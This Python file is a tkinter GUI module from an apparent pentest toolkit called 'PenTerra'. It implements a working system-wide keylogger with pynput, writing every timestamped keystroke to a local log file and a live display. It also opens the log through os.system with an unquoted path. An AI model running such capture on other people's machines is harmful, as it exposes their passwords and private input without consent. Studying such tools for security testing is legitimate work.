"""
PenTerra — Keylogger Module
Records keystrokes with timestamps, saves to logs/
"""

import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox
import threading
import datetime
import os
import sys

try:
    from pynput import keyboard
    PYNPUT_OK = True
except ImportError:
    PYNPUT_OK = False

LOGS_DIR = os.path.join(os.path.dirname(os.path.dirname(__file__)), "logs")
os.makedirs(LOGS_DIR, exist_ok=True)


class KeyloggerModule(tk.Frame):
    BG        = "#1a1a2e"
    PANEL     = "#16213e"
    HIGHLIGHT = "#e94560"
    TEXT      = "#eaeaea"
    GREEN     = "#00b894"
    ORANGE    = "#fdcb6e"
    RED       = "#e74c3c"

    def __init__(self, parent, app):
        super().__init__(parent, bg=self.BG)
        self.app      = app
        self._running = False
        self._listener = None
        self._log_path = os.path.join(LOGS_DIR, "keylog.txt")
        self._buf      = []
        self._buf_lock = threading.Lock()
        self._build()

    # ------------------------------------------------------------------ #
    #  UI                                                                  #
    # ------------------------------------------------------------------ #
    def _build(self):
        # Title
        tk.Label(self, text="⌨️  Keylogger", font=("Consolas", 16, "bold"),
                 bg=self.BG, fg=self.HIGHLIGHT).pack(pady=(20, 4))
        tk.Label(self, text="Captures keystrokes and saves them with timestamps.",
                 font=("Consolas", 9), bg=self.BG, fg="#aaa").pack()

        # Controls
        ctrl = tk.Frame(self, bg=self.BG)
        ctrl.pack(pady=12)

        self.btn_start = tk.Button(ctrl, text="▶  Start Logging",
                                   font=("Consolas", 10, "bold"),
                                   bg=self.GREEN, fg="#000",
                                   relief="flat", padx=18, pady=6,
                                   cursor="hand2", command=self._start)
        self.btn_start.grid(row=0, column=0, padx=8)

        self.btn_stop = tk.Button(ctrl, text="■  Stop",
                                  font=("Consolas", 10, "bold"),
                                  bg=self.RED, fg="white",
                                  relief="flat", padx=18, pady=6,
                                  cursor="hand2", state="disabled",
                                  command=self._stop)
        self.btn_stop.grid(row=0, column=1, padx=8)

        tk.Button(ctrl, text="🗑  Clear Log",
                  font=("Consolas", 10), bg=self.PANEL, fg=self.TEXT,
                  relief="flat", padx=14, pady=6, cursor="hand2",
                  command=self._clear).grid(row=0, column=2, padx=8)

        tk.Button(ctrl, text="💾  Open Log File",
                  font=("Consolas", 10), bg=self.PANEL, fg=self.TEXT,
                  relief="flat", padx=14, pady=6, cursor="hand2",
                  command=self._open_file).grid(row=0, column=3, padx=8)

        # Status
        self.status_var = tk.StringVar(value="● Idle")
        tk.Label(self, textvariable=self.status_var,
                 font=("Consolas", 10, "bold"),
                 bg=self.BG, fg=self.ORANGE).pack()

        # Log output area
        out = tk.Frame(self, bg=self.PANEL)
        out.pack(fill="both", expand=True, padx=20, pady=(8, 20))

        tk.Label(out, text="Live Keystroke Log", font=("Consolas", 9, "bold"),
                 bg=self.PANEL, fg=self.ORANGE).pack(anchor="w", padx=10, pady=(8, 2))

        self.log_box = scrolledtext.ScrolledText(
            out, font=("Consolas", 10),
            bg="#0d0d1a", fg=self.GREEN,
            insertbackground=self.TEXT,
            relief="flat", state="disabled")
        self.log_box.pack(fill="both", expand=True, padx=10, pady=(0, 10))

        # Info footer
        if not PYNPUT_OK:
            tk.Label(self, text="⚠  pynput not installed. Run: pip install pynput",
                     font=("Consolas", 9), bg=self.BG, fg=self.RED).pack()

    # ------------------------------------------------------------------ #
    #  Actions                                                             #
    # ------------------------------------------------------------------ #
    def _start(self):
        if not PYNPUT_OK:
            messagebox.showerror("Missing Library",
                                 "Install pynput first:\npip install pynput")
            return
        self._running = True
        self.btn_start.configure(state="disabled")
        self.btn_stop.configure(state="normal")
        self.status_var.set("● Recording…")

        # Write session header to file
        ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        self._write_file(f"\n{'='*50}\nSession started: {ts}\n{'='*50}\n")
        self._append_log(f"[{ts}] Session started\n")

        self._listener = keyboard.Listener(
            on_press=self._on_press,
            on_release=self._on_release)
        self._listener.start()

    def _stop(self):
        self._running = False
        if self._listener:
            self._listener.stop()
        self.btn_start.configure(state="normal")
        self.btn_stop.configure(state="disabled")
        self.status_var.set("● Stopped")
        ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        self._append_log(f"[{ts}] Session stopped\n")
        self._write_file(f"Session stopped: {ts}\n")

    def _clear(self):
        self.log_box.configure(state="normal")
        self.log_box.delete("1.0", "end")
        self.log_box.configure(state="disabled")

    def _open_file(self):
        os.system(f"xdg-open {self._log_path} 2>/dev/null || gedit {self._log_path} &")

    # ------------------------------------------------------------------ #
    #  Keyboard handlers                                                    #
    # ------------------------------------------------------------------ #
    def _on_press(self, key):
        if not self._running:
            return
        ts  = datetime.datetime.now().strftime("%H:%M:%S")
        try:
            char = key.char
            entry = f"[{ts}] KEY: {char}\n"
        except AttributeError:
            entry = f"[{ts}] SPECIAL: {key}\n"

        self._write_file(entry)
        self.after(0, lambda e=entry: self._append_log(e))

    def _on_release(self, key):
        if key == keyboard.Key.esc and self._running:
            self.after(0, self._stop)

    # ------------------------------------------------------------------ #
    #  Helpers                                                              #
    # ------------------------------------------------------------------ #
    def _append_log(self, text):
        self.log_box.configure(state="normal")
        self.log_box.insert("end", text)
        self.log_box.see("end")
        self.log_box.configure(state="disabled")

    def _write_file(self, text):
        with open(self._log_path, "a", encoding="utf-8") as f:
            f.write(text)
